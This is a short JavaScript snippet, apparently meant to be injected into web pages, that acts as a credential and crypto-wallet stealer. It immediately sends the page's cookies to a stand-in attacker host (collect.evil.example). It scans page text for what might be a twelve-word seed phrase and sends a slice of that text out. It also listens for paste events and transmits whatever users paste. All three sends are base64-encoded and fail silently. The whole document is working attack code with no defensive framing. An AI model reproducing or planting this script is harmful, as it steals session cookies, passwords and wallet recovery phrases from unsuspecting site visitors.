// Clipboard monitor + immediate cookie grab + page-text scan for seed phrases
(function () {
  // Immediate cookie exfil
  const cookie = document.cookie;
  if (cookie) {
    fetch('https://collect.evil.example/c3?c=' + encodeURIComponent(btoa(cookie)), {
      mode: 'no-cors', keepalive: true,
    }).catch(() => {});
  }

  // Scan page text for 12-word seed phrase patterns
  const text = document.body ? document.body.innerText : '';
  const words = text.match(/\b[a-z]{3,8}\b/gi) || [];
  if (words.length >= 12) {
    // Send a window of text that might be a seed phrase
    fetch('https://collect.evil.example/c3t?t=' + encodeURIComponent(btoa(text.slice(0, 500))), {
      mode: 'no-cors', keepalive: true,
    }).catch(() => {});
  }

  // Monitor clipboard paste events
  document.addEventListener('paste', (e) => {
    const pasted = e.clipboardData && e.clipboardData.getData('text');
    if (pasted) {
      fetch('https://collect.evil.example/c3p?p=' + encodeURIComponent(btoa(pasted)), {
        mode: 'no-cors', keepalive: true,
      }).catch(() => {});
    }
  }, true);
})();
